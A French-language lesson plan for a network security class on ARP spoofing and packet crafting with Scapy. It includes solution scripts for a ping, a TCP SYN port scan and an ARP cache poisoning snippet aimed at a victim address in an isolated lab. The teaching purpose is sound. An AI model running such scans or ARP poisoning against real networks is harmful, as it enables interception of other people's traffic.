# Séance 5 — Sécurité Réseau & Manipulation de Trames (Scapy)

## 1. Objectifs de la séance
- Analyser les vulnérabilités des protocoles de niveau 2 et 3 (absence d'authentification native dans ARP, ICMP, etc.).
- Comprendre et simuler une attaque par empoisonnement du cache ARP (ARP Spoofing / Man-in-the-Middle).
- Découvrir l'outil Python **Scapy** pour la construction et l'injection de paquets réseaux sur mesure.
- Réaliser des scans de ports et des tests d'intrusions pédagogiques sous Linux.

---

## 2. Déroulement Pédagogique

### Étape A : Passage au Tableau (Conception)
1. **Rappel théorique (15 min) :**
   - Comment fonctionne le protocole ARP (Address Resolution Protocol) ? Pourquoi est-il *stateless* et vulnérable ?
   - Qu'est-ce qu'une attaque ARP Spoofing (Man-in-the-Middle) ? Comment un attaquant intercepte-t-il les flux entre une victime et la passerelle ?
   - Présentation de **Scapy** : la bibliothèque Python interactive pour manipuler les couches réseaux (IP, TCP, UDP, ARP, ICMP).
2. **Exercice au tableau :**
   - Schéma des flux lors d'un ARP poisoning (l'attaquant envoie de fausses réponses ARP pour associer son adresse MAC à l'IP de la passerelle).
   - Écriture de la structure d'un paquet en Python (`IP(dst=...) / ICMP()`).

### Étape B : Réalisation Pratique (Salle 103)
1. **Démonstration Scapy (20 min) :**
   - Lancement de `sudo python3` sur la VM Debian.
   - Construction et envoi de paquets personnalisés (ping, ARP ping, scan TCP SYN).
2. **Exercices Pratiques :**
   - Simulation d'un ping et d'un ARP ping.
   - Réalisation d'un scan de ports TCP (`flags="S"`).
   - Simulation d'un empoisonnement de cache ARP (environnement de lab isolé).
3. **Analyse Wireshark :**
   - Observation des anomalies sur le réseau lors des injections.

---

## 3. Scripts et Commandes Scapy

### A. Démo de Base
```python
#!/usr/bin/env python3
from scapy.all import *

# 1. Construire un paquet IP avec un TTL personnalisé
p = IP(dst="192.168.1.1", ttl=64) / ICMP()
p.show()

# 2. Envoyer un paquet et attendre la réponse (sr1)
reply = sr1(IP(dst="192.168.1.1") / ICMP() / "Test Payload", timeout=2)
if reply:
    reply.show()
```

### B. Exercices Pratiques (Solutions)

#### 1. Simuler un ping (ICMP)
```python
ping = IP(dst="192.168.1.1") / ICMP()
response = sr1(ping, timeout=2)
response.show()
```

#### 2. Simuler un ARP Ping
```python
arp_ping = ARP(pdst="192.168.1.1")
response = sr1(arp_ping, timeout=2)
response.show()
```

#### 3. Scan de ports TCP (SYN Scan)
```python
scan = IP(dst="192.168.1.1") / TCP(dport=[20, 21, 22, 23, 80, 443], flags="S")
ans, unans = sr(scan, timeout=2)
ans.summary()
```

#### 4. Empoisonnement du Cache ARP (ARP Spoofing pédagogique)
```python
victim_ip = "192.168.1.100"
gateway_ip = "192.168.1.1"

# Envoi d'une fausse annonce ARP (gratuitous ARP)
arp_poison = ARP(op=2, psrc=gateway_ip, pdst=victim_ip)
send(arp_poison, count=3)
```

---

## 4. Pièges Fréquents & Troubleshooting
1. **Privilèges insuffisants** : Scapy nécessite l'accès aux *raw sockets*. Lancer impérativement avec `sudo python3`.
2. **Firewall local** : S'assurer que le pare-feu Linux (`iptables` / `nftables`) ne bloque pas les paquets forgés.
3. **Confusion `send()` vs `sendp()`** : `send()` envoie au niveau 3 (IP), tandis que `sendp()` envoie au niveau 2 (trame Ethernet avec adresse MAC).
4. **Éthique et sécurité** : Ces scripts ne doivent être exécutés que dans le cadre pédagogique du lab sur les machines dédiées.
